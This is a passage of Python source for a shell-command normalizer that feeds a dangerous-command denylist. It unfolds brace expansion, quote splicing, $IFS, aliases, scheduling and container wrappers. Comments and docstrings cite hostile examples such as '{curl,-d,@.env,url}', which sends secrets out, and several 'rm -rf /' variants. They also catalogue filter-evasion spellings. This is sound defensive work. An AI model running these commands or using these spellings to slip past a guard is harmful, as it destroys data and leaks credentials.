                base = values[idx] if -len(values) <= idx \
                    < len(values) else ""
            else:
                base = None
        if not rest:
            return base
        if rest[0] in "^,":
            op = re.match(r"(\^\^|,,|\^|,)", rest)
            if base is None or not op:
                return None
            if op.group(1) == "^^":
                return base.upper()
            if op.group(1) == ",,":
                return base.lower()
            if op.group(1) == "^":
                return base[:1].upper() + base[1:]
            return base[:1].lower() + base[1:]
        if rest.startswith("@") and len(rest) == 2:
            if base is None:
                return None
            return {"Q": base, "U": base.upper(), "L": base.lower(),
                    "u": base[:1].upper() + base[1:],
                    "E": base, "P": base}.get(rest[1])
        word_op = re.match(r"(:[-=+?]|[-=+?])(.*)$", rest, re.DOTALL)
        if word_op and not rest.startswith(":") or (
                word_op and rest[1:2] in "-=+?"):
            op, word = word_op.group(1), _unquote(word_op.group(2))
            if op.endswith("?"):
                return None
            if op.endswith("+"):
                return "" if base == "" else word
            return base if base else word
        sub = re.fullmatch(
            r":\s*\(?\s*(-?\d+)\s*\)?(?::\s*(-?\d+))?", rest)
        if sub:
            if base is None:
                # ${@:1:1} slices the positional list itself.
                if name in ("@", "*") and positional is not None:
                    off = int(sub.group(1))
                    start = off - 1 if off > 0 else off
                    length = int(sub.group(2)) \
                        if sub.group(2) else None
                    picked = positional[start:] if length is None \
                        else positional[start:start + length]
                    return " ".join(picked)
                return None
            off = int(sub.group(1))
            start = off if off >= 0 else max(len(base) + off, 0)
            if sub.group(2) is None:
                return base[start:]
            length = int(sub.group(2))
            end = start + length if length >= 0 \
                else len(base) + length
            return base[start:end]
        trim = re.match(r"(##|#|%%|%)(.*)$", rest, re.DOTALL)
        if trim:
            if base is None:
                return None
            pattern = _glob_re(trim.group(2))
            if trim.group(1).startswith("#"):
                cuts = range(len(base) + 1)
                if trim.group(1) == "##":
                    cuts = reversed(list(cuts))
                for cut in cuts:
                    if re.fullmatch(pattern, base[:cut], re.DOTALL):
                        return base[cut:]
                return base
            cuts = range(len(base) + 1)
            if trim.group(1) == "%":
                cuts = reversed(list(cuts))
            for cut in cuts:
                if re.fullmatch(pattern, base[cut:], re.DOTALL):
                    return base[:cut]
            return base
        subst = re.match(r"(//|/)(.*)$", rest, re.DOTALL)
        if subst:
            if base is None:
                return None
            body = subst.group(2)
            anchor = ""
            if body[:1] in "#%":
                anchor, body = body[0], body[1:]
            if "/" in body:
                pattern, repl = body.split("/", 1)
            else:
                pattern, repl = body, ""
            regex = _glob_re(pattern)
            if anchor == "#":
                regex = "^" + regex
            elif anchor == "%":
                regex = regex + "$"
            return re.sub(regex, lambda _m: _unquote(repl), base,
                          count=0 if subst.group(1) == "//" else 1,
                          flags=re.DOTALL)
        return None

    def expand_once(text: str) -> str:
        def param_repl(m: re.Match) -> str:
            value = param_value(m.group(2))
            if value is None:
                return m.group(0)
            # "${a[@]}" and "$x" (x holding a whole command) are
            # several words once expanded; the quotes would fuse
            # them into one token the rules cannot read.
            if " " in value and m.group(1) \
                    and m.group(1) == m.group(3):
                return value
            return m.group(1) + value + m.group(3)
        text = re.sub(r"(['\"]?)\$\{([^{}]+)\}(['\"]?)",
                      param_repl, text)
        for name, value in assigns.items():
            def plain_repl(m: re.Match, v: str = value) -> str:
                if " " in v and m.group(1) \
                        and m.group(1) == m.group(2):
                    return v
                return m.group(1) + v + m.group(2)
            text = re.sub(r"(['\"]?)\$" + name + r"\b(['\"]?)",
                          plain_repl, text)
        if positional is not None:
            joined = " ".join(positional)
            text = re.sub(r"(['\"]?)\$[@*](['\"]?)",
                          lambda m: joined if " " in joined
                          and m.group(1) == m.group(2)
                          else m.group(1) + joined + m.group(2),
                          text)
            for idx, value in enumerate(positional[:9], 1):
                text = re.sub(r"\$" + str(idx) + r"\b",
                              lambda _m, v=value: v, text)
        return text

    for _ in range(4):
        new = expand_once(cmd)
        if new == cmd:
            break
        cmd = new
    # A loop variable with several words: judge the command once
    # per word it can hold, appended as extra lines. The original
    # spelling stays, so mentions and headers read as written.
    variants: list[str] = []
    for name, words in multi.items():
        if len(words) < 2 or not re.search(
                r"\$\{?" + name + r"\b", cmd):
            continue
        for word in words[:8]:
            variant = re.sub(r"\$\{" + name + r"[^}]*\}|\$" + name
                             + r"\b", lambda _m, w=word: w, cmd)
            if variant != cmd:
                variants.append(variant)
    if variants:
        cmd = cmd + "\n" + "\n".join(variants[:8])
    return cmd


def _expand_braces(cmd: str) -> str:
    """{curl,-d,@.env,url} is one command spelled as a brace list,
    and c{url,at} is two words. Bash expands unquoted braces with a
    top-level comma and no spaces; quoted braces and ${...} are not
    brace expansion, and neither is a { cmd; } group."""
    out: list[str] = []
    i = 0
    quote = ""
    while i < len(cmd):
        ch = cmd[i]
        if quote:
            out.append(ch)
            if ch == quote and (quote == "'" or cmd[i - 1] != "\\"):
                quote = ""
            i += 1
            continue
        if ch in "'\"":
            quote = ch
            out.append(ch)
            i += 1
            continue
        if ch == "{" and (i == 0 or cmd[i - 1] != "$"):
            depth = 0
            j = i
            commas: list[int] = []
            valid = True
            while j < len(cmd):
                c = cmd[j]
                if c == "{":
                    depth += 1
                elif c == "}":
                    depth -= 1
                    if depth == 0:
                        break
                elif depth == 1 and c == ",":
                    commas.append(j)
                elif depth == 1 and c in " \t\n;&|<>":
                    valid = False
                j += 1
            if valid and commas and j < len(cmd) and depth == 0:
                parts = []
                start = i + 1
                for comma in commas + [j]:
                    parts.append(cmd[start:comma])
                    start = comma + 1
                if any(parts):
                    # The word around the group distributes over
                    # every part: {cu,wr}rl is curl + wrrl and
                    # c{url,at} is curl + cat, not cu + wrrl.
                    prefix = "".join(out)
                    cut = max(prefix.rfind(sep)
                              for sep in " \t\n;&|()<>")
                    head, word_prefix = prefix[:cut + 1], \
                        prefix[cut + 1:]
                    k = j + 1
                    while k < len(cmd) and cmd[k] not in \
                            " \t\n;&|()<>":
                        k += 1
                    suffix = cmd[j + 1:k]
                    words = [_expand_braces(word_prefix + part
                                            + suffix)
                             for part in parts]
                    return head + " ".join(words) \
                        + _expand_braces(cmd[k:])
        out.append(ch)
        i += 1
    return "".join(out)


def _definitions(cmd: str) -> list[tuple[str, str, int, bool]]:
    """Function and alias definitions: (name, body, end, is_alias).
    A definition alone runs nothing; the body runs when the name is
    later invoked in command position."""
    definitions = []
    for m in re.finditer(
            r"(?:^|[;&|\n]\s*)(?:function\s+([A-Za-z_][\w-]*)"
            r"(?:\s*\(\s*\))?|([A-Za-z_][\w-]*)\s*\(\s*\))"
            r"\s*\{\s*([^}]*)\}", cmd):
        definitions.append((m.group(1) or m.group(2), m.group(3),
                            m.end(), False))
    for m in re.finditer(
            r"(?:^|[;&|\n]\s*)alias\s+([A-Za-z_][\w-]*)\s*=\s*"
            r"(?:'([^']*)'|\"([^\"]*)\"|([^\s;&|]+))", cmd):
        body = next(g for g in m.groups()[1:] if g is not None)
        definitions.append((m.group(1), body, m.end(), True))
    return definitions


def _invocation_bodies(cmd: str) -> list[str]:
    """Bodies of defined functions/aliases that are invoked later,
    with the invocation's arguments bound ($1... for a function,
    appended for an alias)."""
    bodies = []
    for name, body, end, is_alias in _definitions(cmd):
        for m in re.finditer(
                r"(?:^|[;&|\n]\s*)(?:(?:sudo|env|command|exec|nohup|"
                r"nice|time|builtin|doas|pkexec|torsocks|fakeroot)"
                r"(?:\s+-[A-Za-z]+)*\s+)?" + re.escape(name) +
                r"(?=$|[\s;&|])([^\n;&|]*)", cmd[end:]):
            args = m.group(1).strip()
            if is_alias:
                bodies.append(body + (" " + args if args else ""))
            elif args:
                bodies.append(f"set -- {args}; {body}")
            else:
                bodies.append(body)
    return bodies


def _herestring_arg(args: list[str]) -> str:
    """The literal a here-string feeds, attached or separate:
    bash <<< 'cmd', bash<<<'cmd', and bash <<<cmd alike."""
    for i, arg in enumerate(args):
        if arg == "<<<":
            return " ".join(args[i + 1:])
        if arg.startswith("<<<"):
            rest = " ".join(args[i + 1:])
            return arg[3:] + (" " + rest if rest else "")
    return ""


def _cron_inner(inner: str) -> str:
    """The command a crontab line schedules, schedule stripped."""
    tokens = _word_tokens(inner)
    if tokens and tokens[0].startswith("@"):
        tokens = tokens[1:]
    elif len(tokens) >= 6 and all(
            re.fullmatch(r"[\d*,/-]+", t) for t in tokens[:5]):
        tokens = tokens[5:]
    return " ".join(tokens)


def _scheduled_bodies(pipeline: list[str]) -> list[str]:
    """Literal commands piped into a scheduler: echo '...' |
    crontab - and printf '...' | at now schedule the literal, so
    it is judged as the command it will run. A crontab listing or
    a literal piped anywhere else schedules nothing."""
    bodies = []
    for i, stage in enumerate(pipeline):
        # _command_and_args/_tokens are defined below; resolved
        # at call time.
        name, _args = _command_and_args(_tokens(stage))
        if name not in ("crontab", "at", "batch") or i == 0:
            continue
        for prior in pipeline[:i]:
            pname, pargs = _command_and_args(_tokens(prior))
            if pname not in ("echo", "printf"):
                continue
            literal = " ".join(
                a for a in pargs
                if not re.fullmatch(r"-[A-Za-z]+|%[sbq]", a))
            if literal:
                bodies.append(_cron_inner(literal)
                              if name == "crontab" else literal)
    return bodies


def _collapse_literal_substitution(cmd: str) -> str:
    """$(echo rm) -rf /, `printf rm` -rf /, and $(which rm) -rf /
    run rm; the substitution only spells the command name. Collapse
    the literal-producer forms (echo/printf of one word, which /
    command -v / type -p of one word) to that word. A mention
    stays a mention: echo $(echo rm) becomes echo rm."""
    word = r"['\"]?([\w./-]+)['\"]?"
    producer = (r"(?:(?:echo|printf)(?:\s+-[A-Za-z]+)?"
                r"(?:\s+['\"]?%s['\"]?)?|which|command\s+-v|type\s+-p)")
    cmd = re.sub(r"\$\(\s*" + producer + r"\s+" + word + r"\s*\)",
                 r"\1", cmd)
    cmd = re.sub(r"`\s*" + producer + r"\s+" + word + r"\s*`",
                 r"\1", cmd)
    return cmd


def _normalize_shell(cmd: str) -> str:
    cmd = _decode_ansi_c(cmd)
    cmd = re.sub(r"\$\{IFS[^}]*\}|\$IFS\b", " ", cmd)
    cmd = _collapse_literal_substitution(cmd)
    # Attached here-string: bash<<<'cmd' tokenizes as one word;
    # space the operator so the shell and its literal separate.
    cmd = re.sub(r"(?<=[\w\-/])<<<", " <<<", cmd)
    cmd = _expand_braces(cmd)
    cmd = _expand_assignments(cmd)
    cmd = cmd.replace("''", "").replace('""', "")
    # Backslash splice: r\m, \rm, cur\l. Only before a letter, so
    # escaped spaces and paths keep their meaning.
    cmd = re.sub(r"\\(?=[A-Za-z])", "", cmd)
    # Quote splice: 'r'm, r'm', "cu"rl. A quote between word
    # characters, or wrapping a single fragment, is spelling noise.
    cmd = re.sub(r"(?<![\w\-/])['\"]([\w\-/]+)['\"](?=[\w\-/])", r"\1", cmd)
    cmd = re.sub(r"(?<=[\w\-/])['\"](?=[\w\-/])", "", cmd)
    return cmd


def _split_pipelines(cmd: str) -> list[list[str]]:
    """Split on ; & && || newline (pipeline boundaries) and | (stages),
    respecting quotes. Returns a list of pipelines, each a list of
    stage strings."""
    pipelines: list[list[str]] = []
    stages: list[str] = []
    buf: list[str] = []
    quote = ""
    i = 0
    while i < len(cmd):
        ch = cmd[i]
        if quote:
            buf.append(ch)
            if ch == quote and (quote == "'" or cmd[i - 1] != "\\"):
                quote = ""
            i += 1
            continue
        if ch in "'\"":
            quote = ch
            buf.append(ch)
            i += 1
            continue
        two = cmd[i:i + 2]
        if two in ("&&", "||"):
            stages.append("".join(buf)); buf = []
            pipelines.append(stages); stages = []
            i += 2
            continue
        if two == "|&":
            stages.append("".join(buf)); buf = []
            i += 2
            continue
        if ch == "|":
            stages.append("".join(buf)); buf = []
            i += 1
            continue
        # An & inside a redirection (`2>&1`, `>&2`, `&>log`) is
        # not a background operator; splitting there leaves the
        # fd digit as a fake command head before the real one.
        if ch == "&" and ((buf and buf[-1] in "<>")
                          or cmd[i + 1:i + 2] == ">"):
            buf.append(ch)
            i += 1
            continue
        if ch in ";&\n":
            stages.append("".join(buf)); buf = []
            pipelines.append(stages); stages = []
            i += 1
            continue
        buf.append(ch)
        i += 1
    stages.append("".join(buf))
    pipelines.append(stages)
    return [[s for s in p if s.strip()] for p in pipelines
            if any(s.strip() for s in p)]


def _tokens(stage: str) -> list[str]:
    try:
        return shlex.split(stage, posix=True)
    except ValueError:
        return stage.replace("'", " ").replace('"', " ").split()


def _nested_string_arg(args: list[str], letter: str,
                       long_flags: tuple[str, ...],
                       value_letters: set[str],
                       stop_at_double_dash: bool = True) -> str:
    """The command string a nested-string flag carries, or "".

    `su -lc 'cmd'`, `env -iS 'cmd'`, `script -qc 'cmd'`, and
    `sg docker -c 'cmd'` hide the string in a combined cluster or
    behind a positional, not only in a bare `-c` token. A value
    letter earlier in a cluster takes the rest as its attached
    value (`env -iuS` unsets a variable named S), and a value
    flag in last position eats the next token, so neither is
    mistaken for the nested-string flag."""
    i = 0
    while i < len(args):
        arg = args[i]
        if arg == "--" and stop_at_double_dash:
            break
        if arg in long_flags:
            return args[i + 1] if i + 1 < len(args) else ""
        for flag in long_flags:
            if arg.startswith(flag + "="):
                return arg.split("=", 1)[1]
        if arg.startswith("-") and not arg.startswith("--") \
                and len(arg) > 1:
            letters = arg[1:]
            for idx, ch in enumerate(letters):
                if ch == letter:
                    rest = letters[idx + 1:]
                    if rest:
                        return rest
                    return args[i + 1] if i + 1 < len(args) else ""
                if ch in value_letters:
                    if idx == len(letters) - 1:
                        i += 1  # next token is this flag's value
                    break
        i += 1
    return ""


# Value letters for the nested-string tools that are not wrappers
# with a _WRAPPER_VALUE_FLAGS entry.
_NESTED_VALUE_LETTERS = {
    "su": {"s", "g", "G", "w"},
    "script": {"O", "I", "B", "T", "E", "o"},
    "sg": set(),
}


def _nested_command_string(cmd: str, args: list[str]) -> str:
    """The inner command string for su/runuser/flock/capsh/script/
    sg -c and env -S forms, including combined clusters."""
    if cmd == "env":
        return _nested_string_arg(args, "S", ("--split-string",),
                                  {"u", "C"})
    if cmd in ("su", "runuser", "flock", "capsh", "script", "sg"):
        value_letters = _NESTED_VALUE_LETTERS.get(cmd) or {
            f[1] for f in _WRAPPER_VALUE_FLAGS.get(cmd, set())
            if len(f) == 2}
        return _nested_string_arg(
            args, "c", ("--command",), value_letters,
            stop_at_double_dash=cmd != "capsh")
    if cmd == "npm" and args[:1] == ["exec"]:
        # `npm exec -c 'cmd'` / `--call=cmd`, only before the
        # first positional: `npm exec echo -c x` is echo's flag.
        i = 1
        while i < len(args) and args[i].startswith("-") \
                and args[i] != "--":
            if args[i] in ("-c", "--call"):
                return args[i + 1] if i + 1 < len(args) else ""
            if args[i].startswith("--call="):
                return args[i].split("=", 1)[1]
            if args[i] in ("-p", "--package", "--node-options"):
                i += 1
            i += 1
    return ""


def _cluster_has_letter(args: list[str], letters_wanted: set[str],
                        value_letters: set[str]) -> bool:
    """True when a wanted short flag appears in the leading flag
    tokens, walking clusters so an attached value's letters
    (`sudo -ualice`) are not read as flags."""
    i = 0
    while i < len(args) and args[i].startswith("-") \
            and args[i] not in ("-", "--"):
        arg = args[i]
        if not arg.startswith("--"):
            for idx, ch in enumerate(arg[1:]):
                if ch in letters_wanted:
                    return True
                if ch in value_letters:
                    if idx == len(arg) - 2:
                        i += 1
                    break
        i += 1
    return False


# A redirection may precede the command: `>/tmp/log curl ...`,
# `2>/dev/null rm -rf /`, `FOO=1 <in curl ...` all run the word
# after the redirection. The target is attached (`>log`, `2>&1`)
# or the next token (`> log`). Process substitution `<(cmd)` is
# not a redirection target and is judged on its own elsewhere.
_REDIRECT_RE = re.compile(
    r"^(?:\d+|\{[A-Za-z_]\w*\})?"
    r"(?:&>>?|>>?\|?|<<<?|<<-|<>|>&|<&|<)(.*)$", re.DOTALL)


def _resolve_glob_command(head: str) -> str:
    """The one known command a glob basename can spell, or ""."""
    pattern = ""
    i = 0
    while i < len(head):
        ch = head[i]
        if ch == "*":
            pattern += ".*"
        elif ch == "?":
            pattern += "."
        elif ch == "[" and "]" in head[i + 1:]:
            end = head.index("]", i + 1)
            body = head[i + 1:end]
            if body.startswith("!"):
                body = "^" + body[1:]
            pattern += f"[{body}]"
            i = end
        else:
            pattern += re.escape(ch)
        i += 1
    known = set(_WRAPPERS) | set(_RUNNER_VERBS) | \
        set(_SHELLS) | set(_INTERPRETERS) | {
        "rm", "wipefs", "blkdiscard", "shred", "dd", "shutdown",
        "reboot", "halt", "poweroff", "systemctl", "init",
        "telinit", "find", "chmod", "chown", "truncate", "git",
        "cp", "mv", "install", "ln", "tee", "sed", "awk", "gawk",
        "mawk", "lua", "vim", "nvim", "vi", "ex", "emacs", "tar",
        "zip", "eval", "ssh", "at", "batch", "crontab", "open",
        "xdg-open", "getent", "gpg", "restic", "borg", "borg2",
        "duplicity",
        "cloudflared", "tailscale", "docker", "podman", "buildah",
        "nerdctl", "lxc", "incus", "multipass", "vagrant", "kubectl",
        "oc", "ctr", "limactl", "colima", "minikube", "apptainer",
        "singularity", "npx",
        "bunx", "uvx", "lt", "frpc", "mail", "mutt",
    }
    # Egress and publish-subcommand tables are defined below;
    # they exist by the time any command is judged.
    known |= globals().get("_EGRESS_COMMANDS", set())
    known |= set(globals().get("_EGRESS_SUBCOMMANDS", {}))
    matches = [name for name in known
               if re.fullmatch(pattern, name)]
    return matches[0] if len(matches) == 1 else ""


def _skip_runner_flags(toks: list[str],
                       value_flags: set[str]) -> list[str]:
    """Drop leading flag tokens, eating the value of value flags.
    Stops at `--` (consumed) or the first positional."""
    toks = list(toks)
    while toks and toks[0].startswith("-") and toks[0] != "-":
        flag = toks.pop(0)
        if flag == "--":
            break
        if flag in value_flags and toks:
            toks.pop(0)
            continue
        if not flag.startswith("--"):
            for idx, ch in enumerate(flag[1:]):
                if f"-{ch}" in value_flags:
                    if idx == len(flag) - 2 and toks:
                        toks.pop(0)
                    break
    return toks


def _runner_command(head: str, toks: list[str]) -> list[str] | None:
    """The real command tokens behind a runner verb, or None when
    this is not a run/exec form (`uv pip install`, `conda list`,
    `uv run --script x.py args` where the positionals are script
    arguments, not a command)."""
    rest = _skip_runner_flags(
        toks, _RUNNER_GLOBAL_VALUE_FLAGS.get(head, set()))
    if not rest or rest[0] not in _RUNNER_VERBS[head]:
        return None
    rest = rest[1:]
    if head == "mise" and "--" in rest:
        # `mise exec node@20 -- cmd`: tool specs precede `--`.
        return rest[rest.index("--") + 1:] or None
    if head == "uv":
        for t in rest:
            if not t.startswith("-") or t == "--":
                break
            if t in ("--script", "-m", "--module") or \
                    t.startswith(("--script=", "--module=")):
                return None
    rest = _skip_runner_flags(
        rest, _RUNNER_VALUE_FLAGS.get(head, set()))
    if head in _RUNNER_POSITIONAL_SKIP and len(rest) > 1:
        rest = rest[1:]
    elif head == "nvm" and len(rest) > 1 and re.fullmatch(
            r"v?\d+(\.\d+)*|--lts.*|node|stable|iojs|system",
            rest[0]):
        rest = rest[1:]
    if not rest:
        return None
    if head == "uv" and rest[0].endswith(".py"):
        return None  # `uv run script.py args`: script, not command
    if head == "hatch" and ":" in rest[0] \
            and "/" not in rest[0].split(":", 1)[0]:
        # `hatch run test:pytest`: env:command form.
        rest = [rest[0].split(":", 1)[1]] + rest[1:]
    return rest


# Container/VM boundary forms: `docker exec box rm -rf /`,
# `docker run -v /:/host alpine rm -rf /host`, `kubectl exec
# pod -- curl ...` run the inner command on the other side of
# the boundary, where a bind mount or a production pod makes
# it the same destruction as the bare form. Egress already
# unwrapped exec; the denylist keyed on docker/kubectl and
# judged nothing. Strip the boundary tool, its verb, its
# flags, and the target positional (container, image, pod,
# instance) so the inner command judges like its bare form.
# Read/scoped forms (ps, logs, volume ls, get) are not exec
# forms and keep their own rules.
_CONTAINER_EXEC_VALUE_FLAGS = {
    "-e", "--env", "-u", "--user", "-w", "--workdir",
    "--env-file", "--detach-keys", "-c", "--container",
    "-n", "--namespace", "--pod-running-timeout", "--cwd",
    "--group", "--mode", "-d", "--working-directory",
    "--exec-id", "--shell", "-p", "--profile",
}
_CONTAINER_RUN_VALUE_FLAGS = _CONTAINER_EXEC_VALUE_FLAGS | {
    "-v", "--volume", "--mount", "-p", "--publish", "--name",
    "--network", "--platform", "--entrypoint", "-m",
    "--memory", "--memory-swap", "--cpus", "--cpu-shares",
    "--cpuset-cpus", "--cpuset-mems", "-l", "--label",
    "--add-host", "--dns", "--dns-option", "--dns-search",
    "-h", "--hostname", "--ip", "--ip6", "--mac-address",
    "--restart", "--pull", "--runtime", "--security-opt",
    "--cap-add", "--cap-drop", "--device", "--expose",
    "--log-driver", "--log-opt", "--stop-signal",
    "--stop-timeout", "--health-cmd", "--health-interval",
    "--health-retries", "--health-start-period",
    "--health-timeout", "--cidfile", "--group-add",
    "--annotation", "--isolation", "--snapshotter",
    "--config", "--index", "--service-ports", "--overrides",
    "--image", "--image-pull-policy", "--restart-policy",
    "--requests", "--limits", "--serviceaccount",
    "--target", "--port", "--labels", "--env-from",
    "--volumes-from", "--link", "--alias", "--domainname",
    "--uts", "--ipc", "--pid", "--cgroupns", "--userns",
    "--blkio-weight", "--device-read-bps", "--device-write-bps",
    "--oom-kill-disable", "--pids-limit", "--shm-size",
    "--storage-opt", "--sysctl", "--tmpfs", "--ulimit",
    "--workdir", "--detach-keys", "--gpus", "--device-cgroup-rule",
}
_COMPOSE_GLOBAL_VALUE_FLAGS = {
    "-f", "--file", "-p", "--project-name",
    "--project-directory", "--env-file", "--profile",
    "--ansi", "--progress", "--parallel",
}
# Tools whose exec/run takes flags, one target positional,
# then the inner command.
_CONTAINER_TOOLS = {
    "docker", "podman", "nerdctl", "buildah", "lxc", "incus",
    "multipass", "apptainer", "singularity",
}


def _skip_container_flags(
        toks: list[str],
        value_flags: set[str]) -> tuple[list[str], str]:
    """Drop leading flags like _skip_runner_flags, also
    capturing a --entrypoint value: `docker run --entrypoint
    rm alpine -rf /` runs rm with the post-image tokens as
    its arguments, so the entrypoint is the command head."""
    entrypoint = ""
    rest = list(toks)
    while rest and rest[0].startswith("-") and rest[0] != "-":
        flag = rest.pop(0)
        if flag == "--":
            break
        if flag == "--entrypoint" and rest:
            entrypoint = rest.pop(0)
            continue
        if flag.startswith("--entrypoint="):
            entrypoint = flag.split("=", 1)[1]
            continue
        if flag in value_flags and rest:
            rest.pop(0)
            continue
        if not flag.startswith("--"):
            for idx, ch in enumerate(flag[1:]):
                if f"-{ch}" in value_flags:
                    if idx == len(flag) - 2 and rest:
                        rest.pop(0)
                    break
    return rest, entrypoint


def _container_command(head: str, toks: list[str]) -> list[str] | None:
    """The inner command tokens behind a container/VM boundary
    form, or None when this is not one (docker ps, kubectl
    get, docker run with no command: the image entrypoint
    runs, and there is no literal command to judge)."""
    global_flags = globals().get("_GLOBAL_VALUE_FLAGS", {})
    if head in ("kubectl", "oc"):
        rest = _skip_runner_flags(
            toks, global_flags.get(head, {"-n", "--namespace"}))
        if not rest:
            return None
        verb, rest = rest[0], rest[1:]
        if verb in ("run", "debug"):
            # The command/args follow `--`; without it the
            # image entrypoint runs with no literal command.
            if "--" in rest:
                return rest[rest.index("--") + 1:] or None
            return None
        if verb not in ("exec", "rsh"):
            return None
        rest, _ = _skip_container_flags(
            rest, _CONTAINER_EXEC_VALUE_FLAGS)
        if not rest:
            return None
        rest = rest[1:]  # the pod
        # Flags may also sit between pod and `--`:
        # `kubectl exec pod -c side -- cmd`.
        while rest and rest[0] != "--":
            if rest[0] in ("-c", "--container") and len(rest) > 1:
                rest = rest[2:]
            elif rest[0] in ("-i", "-t", "-it", "-ti"):
                rest = rest[1:]
            else:
                break
        if rest and rest[0] == "--":
            rest = rest[1:]
        return rest or None
    if head == "vagrant":
        rest = _skip_runner_flags(toks, set())
        if not rest or rest[0] != "ssh":
            return None
        rest = rest[1:]
        for flag in ("-c", "--command"):
            if flag in rest:
                inner = " ".join(rest[rest.index(flag) + 1:])
                return _word_tokens(inner) or None
            for tok in rest:
                if tok.startswith(flag + "="):
                    return _word_tokens(
                        tok.split("=", 1)[1]) or None
        return None
    if head in ("colima", "minikube"):
        rest = _skip_runner_flags(toks, {"-p", "--profile"})
        if not rest or rest[0] != "ssh":
            return None
        rest, _ = _skip_container_flags(
            rest[1:], {"-p", "--profile"})
        if rest and rest[0] == "--":
            rest = rest[1:]
        if len(rest) == 1 and " " in rest[0]:
            return _word_tokens(rest[0]) or None
        return rest or None
    if head == "limactl":
        rest = _skip_runner_flags(toks, set())
        if not rest or rest[0] != "shell":
            return None
        rest, _ = _skip_container_flags(
            rest[1:], {"--workdir", "-w", "--shell"})
        if len(rest) < 2:
            return None
        return rest[1:] or None  # skip the instance
    if head == "lima":
        # `lima cmd...` is limactl shell on the default
        # instance; help/version name no command.
        if toks and toks[0] not in ("help", "--help", "-h",
                                    "version", "--version"):
            return list(toks)
        return None
    if head == "ctr":
        rest = _skip_runner_flags(
            toks, global_flags.get("nerdctl", set()))
        if not rest:
            return None
        if rest[0] == "run":
            rest, entrypoint = _skip_container_flags(
                rest[1:], _CONTAINER_RUN_VALUE_FLAGS)
            # image and container id precede the command.
            if len(rest) < 3:
                return None
            inner = rest[2:]
            return ([entrypoint] + inner) if entrypoint else inner
        if rest[:2] == ["task", "exec"]:
            rest, _ = _skip_container_flags(
                rest[2:], _CONTAINER_EXEC_VALUE_FLAGS)
            if len(rest) < 2:
                return None
            return rest[1:] or None
        return None
    if head not in _CONTAINER_TOOLS:
        return None
    rest = _skip_runner_flags(toks, global_flags.get(head, set()))
    if rest and rest[0] == "container":
        rest = rest[1:]
    if rest and rest[0] == "compose":
        rest = _skip_runner_flags(
            rest[1:], _COMPOSE_GLOBAL_VALUE_FLAGS)
        if not rest or rest[0] not in ("exec", "run"):
            return None
        verb, rest = rest[0], rest[1:]
    elif rest and rest[0] in ("exec", "run"):
        verb, rest = rest[0], rest[1:]
    else:
        return None
    if head in ("lxc", "incus", "multipass") and verb != "exec":
        return None
    if head == "buildah" and verb != "run":
        return None
    if head in ("apptainer", "singularity") and verb != "exec":
        # `apptainer run image args` runs the image runscript;
        # the positionals are its arguments, not a command.
        return None
    value_flags = (_CONTAINER_RUN_VALUE_FLAGS if verb == "run"
                   else _CONTAINER_EXEC_VALUE_FLAGS)
    rest, entrypoint = _skip_container_flags(rest, value_flags)
    if not rest:
        return None
    inner = rest[1:]  # skip container/image/service target
    if inner and inner[0] == "--":
        inner = inner[1:]
    if entrypoint:
        return [entrypoint] + inner
    return inner or None


def _borg_with_lock_command(
        args: list[str], repo_env: bool = False) -> list[str] | None:
    """Inner command of `borg with-lock`, or None if not that form.

    Borg 1 spells it `with-lock REPOSITORY COMMAND [ARGS...]`;
    borg2 drops the repository positional (it comes from
    -r/--repo or BORG_REPO) and the command follows directly.
    A repository given by flag or environment therefore settles
    which spelling this is. Without one, a path-like first
    positional is the repository and a bare known command name
    is the command, so both spellings judge the command that
    actually runs under the lock instead of neither."""
    sub = _subcommand_args("borg", args)
    if sub[:1] != ["with-lock"]:
        return None
    repo_given = repo_env
    for tok in args:
        if tok == "with-lock":
            break
        if tok == "-r" or tok.startswith(("--repo=", "-r/")) \
                or (tok.startswith("-") and not tok.startswith("--")
                    and tok.endswith("r") and len(tok) > 2):
            repo_given = True
    rest = sub[1:]
    # Common options may sit between with-lock and the
    # repository/command (`with-lock --lock-wait 5 /repo cmd`).
    while rest and rest[0].startswith("-") and rest[0] != "-":
        flag = rest.pop(0)
        if flag == "--":
            break
        if flag in ("-r", "--repo"):
            repo_given = True
            if rest:
                rest.pop(0)
        elif flag.startswith(("--repo=", "-r/")):
            repo_given = True
        elif flag in _GLOBAL_VALUE_FLAGS["borg"] and rest:
            rest.pop(0)
    if not rest:
        return None
    if repo_given:
        return rest
    if len(rest) >= 3 and rest[1] == "--":
        return rest[2:]  # REPOSITORY -- COMMAND
    if len(rest) == 1:
        return rest
    known = (_WRAPPERS | _SHELLS | _INTERPRETERS | _SQL_CLIENTS
             | _EGRESS_COMMANDS
             | {"rm", "rmdir", "dd", "shred", "wipefs", "chmod",
                "chown", "kill", "shutdown", "reboot", "halt",
                "poweroff", "find", "cp", "mv", "ln", "sed", "tar",
                "zip", "git", "gh", "aws", "gcloud", "az",
                "kubectl", "docker", "terraform", "borg", "borg2",
                "restic", "kopia", "velero", "echo", "ls", "cat"})
    first = rest[0]
    if first.rsplit("/", 1)[-1] in known and "::" not in first:
        return rest  # borg2 form: the command itself
    if "/" in first or "::" in first or "://" in first \
            or first.startswith(("~", ".")) \
            or re.match(r"^[\w.+-]+@[\w.-]+:", first):
        return rest[1:]  # borg 1 form: repository, then command
    # A bare word is a repository name when a command follows
    # it, and the command itself when flags or plain arguments
    # follow (`with-lock backup rsync ...` vs `with-lock ls -la`).
    nxt = rest[1]
    if nxt == "--":
        return rest[2:] if len(rest) > 2 else rest
    if nxt.startswith("-"):
        return rest
    if nxt.rsplit("/", 1)[-1] in known or "/" in nxt:
        return rest[1:]
    return rest


def _command_and_args(tokens: list[str]) -> tuple[str, list[str]]:
    """Strip env assignments and wrapper commands (sudo, env, xargs,
    timeout 5, busybox...) so rules see the real command."""
    toks = list(tokens)
    borg_repo_env = False
    while toks:
        # Command position also follows shell grouping and control
        # keywords: `{ rm ...; }`, `(rm ...)`, `if rm ...; then`,
        # `while rm ...; do`, `! rm ...` all run rm.
        if toks[0] in ("!", "{", "then", "do", "else", "if", "elif",
                       "while", "until", "done", "fi", "esac", "}"):
            toks.pop(0)
            continue
        if toks[0].startswith("("):
            stripped = toks[0].lstrip("(")
            if not stripped:
                toks.pop(0)
                continue
            toks[0] = stripped
            if toks[-1].endswith(")"):
                toks[-1] = toks[-1][:-1]
        # `coproc NAME { cmd; }`: the name and brace are not the
        # command.
        if toks[0] == "coproc" and len(toks) > 2 and toks[2] == "{":
            toks = toks[3:]
            continue
        # `case x in x) curl ...;; esac`: the header and the arm
        # pattern are not the command; the arm body is.
        if toks[0] == "case" and "in" in toks[:4]:
            toks = toks[toks.index("in") + 1:]
